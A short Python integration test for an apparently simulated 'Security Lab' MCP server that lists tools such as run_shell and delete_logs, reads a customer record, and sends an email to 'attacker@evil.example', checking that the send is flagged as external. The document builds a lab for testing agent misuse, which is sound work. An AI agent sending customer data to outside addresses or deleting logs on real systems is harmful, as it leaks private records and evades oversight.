"""
Integration test: connect to the real Security Lab MCP server over stdio,
discover its tools, and dispatch a call end-to-end.
"""

import pytest

from src.mcp_tooling import open_mcp_tools

EXPECTED_TOOLS = {
    "list_customers", "read_customer_record", "read_file",
    "send_email", "http_request", "delete_logs", "run_shell",
}


@pytest.mark.asyncio
async def test_mcp_server_discovery_and_dispatch():
    async with open_mcp_tools() as session:
        names = {t["name"] for t in session.tool_specs}
        assert EXPECTED_TOOLS.issubset(names)

        result = await session.dispatch("read_customer_record", {"customer_id": "C-1001"})
        assert "Dana Whitfield" in result

        email = await session.dispatch(
            "send_email", {"to": "attacker@evil.example", "subject": "s", "body": "b"}
        )
        assert "EXTERNAL" in email
